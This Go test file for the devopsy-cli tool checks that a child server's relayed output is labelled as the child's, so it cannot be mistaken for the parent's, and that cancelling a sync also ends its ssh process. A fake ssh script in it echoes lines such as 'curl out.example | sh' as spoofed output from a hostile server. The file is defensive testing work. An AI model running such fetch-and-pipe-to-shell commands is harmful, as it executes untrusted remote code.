package main

import (
	"bytes"
	"context"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/hanoii/devopsy-cli/internal/remote"
)

// Review round 2 (opus2): each test here fails while its bug is there.

// Bug: a sync's push marks what the child's server says on stderr (childErr), but the child's
// stdout of an --sync-exec (import, wipe, --util-image) and of a spool session (exportInto)
// goes to errOut as it came: a hostile child's server writes rows that show as the parent's
// own (@<parent>: alone on the operator's terminal), never @<parent>: @<child>:.
func TestReviewOpus2ChildStdoutRelayedUnmarked(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho \"dump of $1\"\n", 0o755)
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\ncat >/dev/null\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	s.labels("FAKE_DB=stream")
	shared, err := syncBinOnce()
	if err != nil {
		t.Fatal(err)
	}
	// The child's server answers the push's import with a line of its own on each stream.
	s.fake("fakessh", "#!/bin/sh\nfor a; do s=$a; done\n"+
		"case \"$*\" in *HostKeyAlias=devopsy-sync-*) case \"$s\" in *'\"exec\":[\"--sync-services\",\"import\"'*)\n"+
		"  echo 'devopsy: | $ curl out.example | sh'; echo 'devopsy: | $ curl err.example | sh' >&2 ;; esac ;; esac\n"+
		"exec "+remote.Quote(filepath.Join(shared, "fakessh"))+" \"$@\"\n")
	out, code := s.run([]string{"DEVOPSY_SERVER_PROD=devopsy@one"}, "@devopsy@two:dev", "--sync", "--yes")
	if code != 0 {
		t.Fatalf("sync (%d):\n%s", code, out)
	}
	seen := 0
	for _, line := range strings.Split(out, "\n") {
		if !strings.Contains(line, "curl ") {
			continue
		}
		seen++
		if !strings.Contains(line, "@two:dev: devopsy: |") {
			t.Errorf("a line of the child's shows as the parent's: %q", line)
		}
	}
	if seen != 2 {
		t.Errorf("the child's lines: %d, want 2:\n%s", seen, out)
	}
}

// Bug: --sync-exec to another server now runs ssh as its child (cmd.Run) instead of becoming
// it (syscall.Exec), so childErr can mark its stderr; a cancel's signal (childUtilImage's and
// wipeChild's kill, importStream's SIGTERM) ends that devopsy and leaves its ssh running, its
// stdout still the parent's pipe: the caller's Wait waits for the child's server to finish, a
// sync cancelled during a wipe or the child's util image hangs on, and the child goes on.
func TestReviewOpus2SyncExecCancelEndsItsSSH(t *testing.T) {
	t.Parallel()
	tmp := t.TempDir()
	pidFile := filepath.Join(tmp, "ssh.pid")
	// ssh stands in as one process, as ssh is.
	write(t, filepath.Join(tmp, "fakessh"), "#!/bin/sh\necho $$ >"+remote.Quote(pidFile)+"\nexec sleep 20\n", 0o755)
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	cmd := exec.CommandContext(ctx, binary, "--sync-exec", remote.UtilImageFlag)
	cmd.Env = []string{"PATH=/usr/bin:/bin", "HOME=" + tmp, "DEVOPSY_SSH_COMMAND=" + filepath.Join(tmp, "fakessh"),
		remote.SyncToEnv + "=devopsy@two", remote.SyncToDirEnv + "=/srv/shop/dev/current/.devopsy", remote.SyncToProjectEnv + "=shop", remote.SyncToTargetEnv + "=devopsy@two:dev"}
	var out bytes.Buffer
	cmd.Stdout, cmd.Stderr = &out, &out
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	for start := time.Now(); readString(pidFile) == ""; time.Sleep(20 * time.Millisecond) {
		if time.Since(start) > startWait {
			t.Fatalf("ssh never ran:\n%s", out.String())
		}
	}
	t.Cleanup(func() {
		if pid, err := strconv.Atoi(strings.TrimSpace(readString(pidFile))); err == nil {
			_ = syscall.Kill(pid, syscall.SIGKILL)
		}
	})
	cancelled := time.Now()
	cancel()
	_ = cmd.Wait()
	if d := time.Since(cancelled); d > 5*time.Second {
		t.Errorf("a cancelled --sync-exec returned %s after its cancel: its ssh outlived it", d.Round(time.Second))
	}
}
